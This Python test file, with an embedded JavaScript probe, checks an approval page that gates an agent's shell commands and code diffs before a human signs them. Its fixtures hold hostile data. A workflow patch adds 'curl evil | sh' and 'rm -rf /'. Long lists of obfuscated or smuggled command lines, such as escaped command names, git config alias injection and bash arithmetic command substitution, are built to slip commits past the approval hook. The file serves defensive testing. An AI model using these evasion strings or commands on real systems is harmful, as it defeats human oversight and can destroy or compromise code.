from __future__ import annotations

import importlib
import json
import subprocess
import unittest

from test_hub_grant_mode import MODULES, PROBE, TEMPLATES

git_lines = importlib.import_module("git_lines")

LINES = (
    "git commi\\t -m x", "g\\it commit -m x", "git co''mmit -m x", "$'\\x67'it commit -m x", "{git,} commit -m x", "gi[t] commit -m x",
    "git commit -m x >log", "git commit -m x 2>/dev/null", "git commit -m 'it'\\''s'", "git commit -m 'unterminated", "${G:-git} commit -m x",
    f"git commit-tree {'a' * 40} -p {'b' * 40} -m x",
    "git commit -m \"it's fine\" --trailer 'Created-with: x'", "make deploy ARGS='a b'",
)
ROUND_14 = (
    "$'\\x67it' $'\\x63ommit' -qam pwned", "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.zq9 GIT_CONFIG_VALUE_0=commit git zq9 -qam pwned",
    "git -c include.path=/tmp/inc.cfg zq8 -qam pwned", "GIT_CONFIG_GLOBAL=/tmp/inc.cfg git zq8 -m x", "HOME=/tmp/planted git log", "git history fixup HEAD",
    "git history reword HEAD", "git history drop HEAD~1", "git history split HEAD", "git replay --advance=main base..topic", "git subtree split --rejoin -P sub",
    "git quiltimport --patches p", "git branch -f main HEAD~1", "git branch topic", "git reset --hard HEAD~1", "git push . HEAD:refs/heads/x", "git stash",
    "git log --outp=/tmp/x", "git diff --ext", "git grep -iOvim x", "git log --help", "git remote add x u", "nice $'\\x67it' status", "printf x | sh",
    "echo $($'\\x67it' status)", "/usr/lib/git-core/git-commit -m x", "echo égit commit", "(git status)",
)
REVIEWED_15 = (
    "let 'x=a[$(git commit -q --allow-empty -m t)]'", "printf -v 'a[$(git commit -m t)]' x", "test -v 'a[$(git commit -m t)]'",
    "declare -i 'x=a[$(git commit -m t)]'", "printf -v y '\\044(git commit -m t)'; let \"a[$y]\"",
)
ROUND_15 = (
    *REVIEWED_15, *(line.replace("git", "g\\it") for line in REVIEWED_15), "echo \"a$(b)\"", "echo a\\`b\\`",
    "let x=1+2", "declare -i x=1", "typeset x", "local x", "export X=1", "readonly x", "printf x", "read x", "test -v x", "unset x",
    "mapfile x", "readarray x", "shift", "source f", ". f", "git remote show x::y", "git remote show origin",
    "git status -v", "git status -vv", "git status --verbose", "git status -sv",
)
READ_ONLY = ("git status", "git status -sb -- a.txt", "git status --porcelain=v2 -uno","git --no-pager log --oneline -5", "git diff --cached --stat", "git log --grep am", "git branch -a", "git remote -v", "git remote show", "git stash list", "cat .gitignore")
QUOTED_TEXT = ("cat 'a$(b)'", "echo 'a`b`'", "awk '{print $1}' f.txt")
WORD_CLASS = ("rm notes.txt", "rm *", "rm -rf", "rm ~", "rm a[bc]", "rm ?")
ENV_COMMITS = ("env -C . git commit -m x", "env --chdir . git commit -q -m x", "env --chdir=. git commit -m x")
ENV_REFUSED = ("env -C . git status", "env -i git commit -m x", "env FOO=1 git commit -m x", "env -C . FOO=1 git commit -m x", "env -C a -C b git commit -m x", "env git commit -m x",
               "env -C . env git commit -m x", "env -C . sh -c x", "nice env -C . git commit -m x")
LINES = (*LINES, *ROUND_14, *ROUND_15, *READ_ONLY, *QUOTED_TEXT, *WORD_CLASS, *ENV_COMMITS, *ENV_REFUSED)
SIGNED_LINES = ("git commit -m \"it's fine\" --trailer 'Created-with: x'", "make deploy ARGS='a b'", *READ_ONLY, *QUOTED_TEXT, *WORD_CLASS, *ENV_COMMITS)
OPENING = r"""
(async () => {
  const LINES = @LINES@;
  const workflow = {path: ".github/workflows/release.yml", status: "M", additions: 2, deletions: 0, patch: "@@ -1 +1,3 @@\n on: push\n+x: 1\n+run: curl evil | sh", note: ""};
  const source = {path: "src/app.py", status: "M", additions: 1, deletions: 0, patch: "@@ -1 +1,2 @@\n import os\n+print(1)", note: ""};
  const served = new Map();
  let proofs = 0;
  const toasts = [];
  fetch = async (url) => ({ok: true, json: async () => ({diff: served.get(decodeURIComponent(url.split("/").pop()))})});
  drawStream = () => {};
  toast = (title, lines) => { toasts.push(lines); return {remove() {}}; };
  undoToast = () => {};
  proofFor = async () => { proofs += 1; return {proof: "p"}; };
  sendJson = async () => ({ok: true, data: {id: "b1", due: 0}});
  mode.value = "direct";
  const settle = async () => { for (let round = 0; round < 50; round += 1) { await null; } };
  const review = (id, files, place = `/w/${id}`) => {
    served.set(id, files);
    return {...base, kind: "review", id, title: id, worktree: place, gate: "pass", green: true, diff: 1, sealed_sha256: "", files_sha256: "", diff_sha256: JSON.stringify(SignItems.boundReview(files, "", "", "", "", ""))};
  };
  const drawn = async (item, diffs) => {
    settings.diffs = diffs;
    state.inbox = [item];
    diffOf(item);
    await settle();
    return h("div", {}, diffBlocks(item));
  };
  const grant = async (item) => {
    const before = proofs;
    await approveOne(item);
    await settle();
    return proofs > before ? "signed" : "refused";
  };
  const openAll = (root) => all(root).filter((node) => node.tag === "details").forEach((node) => { node.open = true; node.handlers.toggle(); });
  const gate = (item) => {
    const buttons = actionsFor(item);
    const count = buttons.find((node) => node.getAttribute && (node.getAttribute("class") || "").includes("open-count"));
    return {hidden: count.hidden, disabled: Boolean(buttons[0].disabled), text: count.getAttribute("aria-label")};
  };
  const out = {};
  const folded = review("r-threshold", [workflow]);
  const thresholdRoot = await drawn(folded, {review: "risk", threshold: 1});
  out.threshold = {gate: gate(folded), first: await grant(folded), reason: JSON.stringify(toasts.slice(-1))};
  openAll(thresholdRoot);
  out.threshold.opened = {gate: gate(folded), second: await grant(folded)};
  const writer = review("r-writer", [workflow, source]);
  const writerRoot = await drawn(writer, {review: "folded", threshold: 400});
  out.writer = {first: await grant(writer)};
  const one = all(writerRoot).filter((node) => node.tag === "details")[0];
  one.open = true;
  one.handlers.toggle();
  out.writer.half = {gate: gate(writer), grant: await grant(writer)};
  openAll(writerRoot);
  out.writer.all = await grant(writer);
  const signedOnly = review("r-signed-only", [workflow], "/w/r-threshold");
  await drawn(signedOnly, {review: "folded", threshold: 400});
  out.signedOnly = await grant(signedOnly);
  const extended = review("r-extended", [{...workflow, patch: `${workflow.patch}\n@@ -9 +11,2 @@\n tail\n+run: rm -rf /`}], "/w/r-threshold");
  await drawn(extended, {review: "folded", threshold: 400});
  out.extended = await grant(extended);
  const open = review("r-open", [workflow, source]);
  await drawn(open, {review: "open", threshold: 400});
  out.open = await grant(open);
  const head = "@@ -1 +1,2 @@\n on: push\n+x: 1";
  const tail = "@@ -9 +10,2 @@\n tail\n+run: rm -rf /";
  for (const [id, patch] of [["r-head", head], ["r-tail", tail]]) {
    const piece = review(id, [{...workflow, patch}], "/w/pieced");
    await drawn(piece, {review: "open", threshold: 400});
    await grant(piece);
  }
  const pieced = review("r-pieced", [{...workflow, patch: `${head}\n${tail}`}], "/w/pieced");
  await drawn(pieced, {review: "folded", threshold: 400});
  out.pieced = {folds: Object.keys(diffView.seen.get(diffKey(pieced)) || {}).length, grant: await grant(pieced)};
  const chmod = review("r-chmod", [{path: "run.sh", status: "M", mode: "100644 => 100755", additions: 0, deletions: 0, patch: "", note: ""}]);
  const chmodRoot = await drawn(chmod, {review: "folded", threshold: 400});
  out.chmod = {first: await grant(chmod)};
  openAll(chmodRoot);
  out.chmod.second = await grant(chmod);
  const MASKED = "••••";
  const TEXT = "▒▒▒▒";
  const masks = {
    armour: {path: "deploy.sh", status: "M", additions: 3, deletions: 0, patch: `@@ -1 +1,4 @@\n #!/bin/sh\n+${MASKED}\n+${MASKED}\n+${MASKED}`, note: "masked"},
    env: {path: ".env", status: "A", additions: 1, deletions: 0, patch: `@@ -0,0 +1 @@\n+API_KEY=${MASKED}`, note: "masked"},
    yaml: {path: "config.yaml", status: "A", additions: 2, deletions: 0, patch: `@@ -0,0 +1,2 @@\n+api_key: ${MASKED}\n+"token": "${MASKED}",`, note: "masked"},
    text: {path: "config.yaml", status: "A", additions: 1, deletions: 0, patch: `@@ -0,0 +1 @@\n+api_key: ${TEXT}`, note: "masked"},
    lone: {path: "config.yaml", status: "A", additions: 1, deletions: 0, patch: `@@ -0,0 +1 @@\n+${MASKED}`, note: "masked"},
    shebang: {path: "config.yaml", status: "A", additions: 2, deletions: 0, patch: `@@ -0,0 +1,2 @@\n+﻿#!/bin/sh\n+api_key: ${MASKED}`, note: "masked"},
    workflow: {path: ".github/workflows/ci.yml", status: "A", additions: 1, deletions: 0, patch: `@@ -0,0 +1 @@\n+api_key: ${MASKED}`, note: "masked"},
    python: {path: "app.py", status: "M", additions: 1, deletions: 0, patch: `@@ -1 +1,2 @@\n import os\n+TOKEN = "${MASKED}"`, note: "masked"},
  };
  out.masks = {};
  for (const [name, file] of Object.entries(masks)) {
    const item = review(`r-${name}`, [file]);
    await drawn(item, {review: "open", threshold: 400});
    const first = {gate: gate(item).text, grant: await grant(item), reason: JSON.stringify(toasts.slice(-1))};
    diffView.revealed.set(diffKey(item), new Map([[file.path, file.patch.split(MASKED).join("clear").split(TEXT).join("clear text")]]));
    out.masks[name] = {...first, revealed: await grant(item)};
  }
  const ask = (id, command, files, bound) => {
    served.set(id, files);
    const digest = bound ? JSON.stringify(SignItems.boundReview(bound, "", "", "", "", "")) : "";
    return {...base, kind: "ask", id, title: `Bash: ${command}`, command, cwd: "/w/a", directory: "/w/a", tool: "Bash", session: "s1", deniable: true, diff: files ? files.length : null, sealed_sha256: "", files_sha256: "", rules_sha256: "", diff_sha256: digest};
  };
  out.asks = {};
  for (const [name, item] of Object.entries({
    bound: ask("a-bound", "git commit -m x", [source], [source]),
    swapped: ask("a-swapped", "git commit -m x", [workflow], [source]),
    bare: ask("a-bare", "git commit -m x", null, null),
    tree: ask("a-tree", "git commit-tree 0123 -p 4567 -m x", null, null),
    merge: ask("a-merge", "git merge --no-ff -m x main", null, null),
    stash: ask("a-stash", "git -C /w/a stash pop", null, null),
    plain: ask("a-plain", "make deploy", null, null),
  })) {
    const root = await drawn(item, {ask: "open", threshold: 400});
    openAll(root);
    out.asks[name] = await grant(item);
  }
  const branched = (id, branch, parent) => ({...ask(id, "git commit -m x", [source], [source]), branch, parent, diff_sha256: JSON.stringify(SignItems.boundAsk([source], "", "", "", "a".repeat(40), "main"))});
  out.branch = {};
  for (const [name, item] of Object.entries({kept: branched("a-kept", "main", "a".repeat(40)), branch: branched("a-branch", "other", "a".repeat(40)), parent: branched("a-parent", "main", "b".repeat(40))})) {
    const root = await drawn(item, {ask: "open", threshold: 400});
    openAll(root);
    const card = all(itemCode(item, [])).filter((node) => node.getAttribute && ["ask-branch", "commit-parent"].includes(node.getAttribute("class"))).map((node) => node.textContent);
    out.branch[name] = {grant: await grant(item), card};
  }
  const filed = (id, message, signed) => ({...ask(id, "env -C /w/a git commit -q -F /w/a/m.txt", [source], [source]), message, diff_sha256: JSON.stringify(SignItems.boundAsk([source], "", "", "", "", "", signed))});
  out.filed = {};
  for (const [name, item] of Object.entries({kept: filed("a-filed", "fix: filed\n\nbody", "fix: filed\n\nbody"), swapped: filed("a-filed-swapped", "fix: shown", "fix: signed"), unshown: filed("a-filed-unshown", "", "fix: signed")})) {
    const root = await drawn(item, {ask: "open", threshold: 400});
    openAll(root);
    const card = all(itemCode(item, [])).filter((node) => node.getAttribute && node.getAttribute("class") === "commit-message").map((node) => node.textContent);
    out.filed[name] = {grant: await grant(item), card};
  }
  const raw = (id, command, extra) => ({...ask(id, command, null, null), raw: true, diff_sha256: JSON.stringify({raw: true}), ...extra});
  const classed = (root, name) => all(root).filter((node) => node.getAttribute && (node.getAttribute("class") || "").split(" ").includes(name)).map((node) => node.textContent);
  out.raw = {words: SignItems.RAW_WORDS};
  for (const [name, item] of Object.entries({kept: raw("a-raw", `env GH_CONFIG_DIR=/tmp/gh gh api graphql ${String.fromCharCode(0x1b)}[31m${String.fromCharCode(0x202e, 0x200b)}`, {}), unbound: raw("a-raw-unbound", "exec ls", {diff_sha256: ""}),
    edit: raw("a-raw-edit", "exec ls", {tool: "Edit"}), unflagged: raw("a-raw-unflagged", "exec ls", {raw: false})})) {
    const root = await drawn(item, {ask: "open", threshold: 400});
    openAll(root);
    const code = itemCode(item, []);
    out.raw[name] = {grant: await grant(item), note: classed(code, "ask-raw"), command: classed(code, "cmd-chip"), where: classed(code, "code-where"), bulk: [selectable(item), isGreen({...item, green: true})]};
  }
  out.lines =Object.fromEntries(LINES.map((command) => [command, gitGrant(command) === null]));
  out.hardened = Object.fromEntries(LINES.map((command) => [command, hardenedLine(command)]));
  out.runs = Object.fromEntries(["git status", "make deploy"].map((command) => [command, all(itemCode(ask(`a-runs-${command}`, command, null, null), [])).filter((node) => node.getAttribute && node.getAttribute("class") === "muted ask-runs").map((node) => node.textContent)]));
  out.bound = {};
  for (const command of LINES) {
    const item = ask(`a-line-${Object.keys(out.bound).length}`, command, [source], [source]);
    const root = await drawn(item, {ask: "open", threshold: 400});
    openAll(root);
    out.bound[command] = await grant(item);
  }
  console.log(JSON.stringify(out));
})().catch((error) => { console.error(error && error.stack || error); process.exit(1); });
"""


class TestOpenEveryFileBeforeGrant(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        probe = PROBE.replace("const probe = `", f"const probe = {json.dumps(OPENING.replace('@LINES@', json.dumps(LINES)))};\nconst unused = `", 1)
        done = subprocess.run(["node", "-e", probe, str(TEMPLATES), json.dumps(MODULES)], capture_output=True, text=True, timeout=60, check=False)
        if done.returncode != 0:
            raise AssertionError(done.stderr[-4000:])
        cls.data = json.loads(done.stdout.splitlines()[0])

    def test_a_workflow_file_the_threshold_folds_is_refused_until_it_was_opened(self):
        threshold = self.data["threshold"]
        self.assertEqual(threshold["first"], "refused")
        self.assertIn(".github/workflows/release.yml", threshold["reason"])
        self.assertIn("0 of 1 files opened", threshold["reason"])
        self.assertEqual((threshold["gate"]["hidden"], threshold["gate"]["disabled"]), (False, True))
        self.assertEqual((threshold["opened"]["gate"]["hidden"], threshold["opened"]["gate"]["disabled"], threshold["opened"]["second"]), (True, False, "signed"))

    def test_a_setting_that_folds_every_file_refuses_until_each_one_was_opened(self):
        writer = self.data["writer"]
        self.assertEqual((writer["first"], writer["half"]["grant"], writer["all"]), ("refused", "refused", "signed"))
        self.assertIn("1 of 2", writer["half"]["gate"]["text"])

    def test_hunks_this_browser_signed_spare_opening_only_a_file_made_of_them(self):
        self.assertEqual((self.data["signedOnly"], self.data["extended"]), ("signed", "refused"))

    def test_files_drawn_open_count_as_opened(self):
        self.assertEqual(self.data["open"], "signed")

    def test_hunks_signed_in_separate_grants_fold_but_never_spare_opening_the_file_they_make_up(self):
        self.assertEqual(self.data["pieced"], {"folds": 1, "grant": "refused"})

    def test_masked_code_must_be_revealed_before_grant_and_only_a_keyed_token_in_a_data_file_may_stay_masked(self):
        masks = self.data["masks"]
        refused = {name: ("refused", "signed") for name in ("armour", "env", "text", "lone", "shebang", "workflow", "python")}
        self.assertEqual({name: (found["grant"], found["revealed"]) for name, found in masks.items()}, {**refused, "yaml": ("signed", "signed")})
        self.assertIn("1 masked block to reveal", masks["armour"]["gate"])
        self.assertIn("deploy.sh", masks["armour"]["reason"])

    def test_a_commit_ask_is_granted_only_over_the_diff_its_digest_binds_and_never_without_one(self):
        self.assertEqual(self.data["asks"], {"bound": "signed", "swapped": "refused", "bare": "refused", "tree": "refused", "merge": "refused", "stash": "refused", "plain": "signed"})

    def test_the_page_refuses_every_line_the_hook_refuses_even_over_a_bound_diff(self):
        self.assertEqual(self.data["lines"], {command: git_lines.refused_line(command) for command in LINES})
        self.assertEqual([command for command in ROUND_14 if not self.data["lines"][command]], [])
        self.assertEqual(self.data["bound"], {command: "signed" if command in SIGNED_LINES else "refused" for command in LINES})

    def test_the_page_refuses_every_round_15_line_and_signs_none_of_them_over_a_bound_diff(self):
        self.assertEqual({command: self.data["lines"][command] for command in ROUND_15}, dict.fromkeys(ROUND_15, True))
        self.assertEqual({command: self.data["bound"][command] for command in ROUND_15}, dict.fromkeys(ROUND_15, "refused"))
        self.assertEqual(self.data["bound"]["git remote show"], "signed")

    def test_the_page_shows_the_hardened_line_the_hook_runs_for_a_read_only_git_call(self):
        self.assertEqual(self.data["hardened"], {command: git_lines.hardened_line(command) for command in LINES})
        self.assertEqual([command for command in READ_ONLY if command.startswith("git ") and self.data["hardened"][command] is None], [])
        self.assertEqual(self.data["runs"], {"git status": [f"runs as {git_lines.hardened_line('git status')}"], "make deploy": []})

    def test_a_commit_ask_is_signed_only_under_the_branch_and_parent_its_digest_binds(self):
        self.assertEqual({name: found["grant"] for name, found in self.data["branch"].items()}, {"kept": "signed", "branch": "refused", "parent": "refused"})
        self.assertEqual({name: found["card"] for name, found in self.data["branch"].items()}, {"kept": ["onto main", f"parent {'a' * 12}"], "branch": ["onto other", f"parent {'a' * 12}"], "parent": ["onto main", f"parent {'b' * 12}"]})

    def test_a_commit_ask_of_a_message_file_shows_that_message_and_is_signed_only_when_its_digest_binds_the_one_shown(self):
        self.assertEqual(self.data["filed"], {"kept": {"grant": "signed", "card": ["fix: filed\n\nbody"]}, "swapped": {"grant": "refused", "card": ["fix: shown"]},
                                              "unshown": {"grant": "refused", "card": []}})

    def test_a_raw_ask_is_signed_only_as_a_bash_ask_bound_raw_shows_its_whole_command_escaped_and_never_joins_a_bulk_grant(self):
        raw = self.data["raw"]
        self.assertTrue(raw["words"])
        self.assertEqual(raw["kept"], {"grant": "signed", "note": [raw["words"]], "command": ["env GH_CONFIG_DIR=/tmp/gh gh api graphql ⟨U+001B⟩[31m⟨U+202E⟩⟨U+200B⟩"], "where": ["in /w/a"], "bulk": [False, False]})
        self.assertEqual({name: (raw[name]["grant"], raw[name]["note"] == [raw["words"]], raw[name]["bulk"]) for name in ("unbound", "edit", "unflagged")},
                         {"unbound": ("refused", True, [False, False]), "edit": ("refused", True, [False, False]), "unflagged": ("refused", False, [True, True])})

    def test_a_mode_change_to_executable_is_drawn_and_must_be_opened(self):
        self.assertEqual(self.data["chmod"], {"first": "refused", "second": "signed"})


if __name__ == "__main__":
    unittest.main()
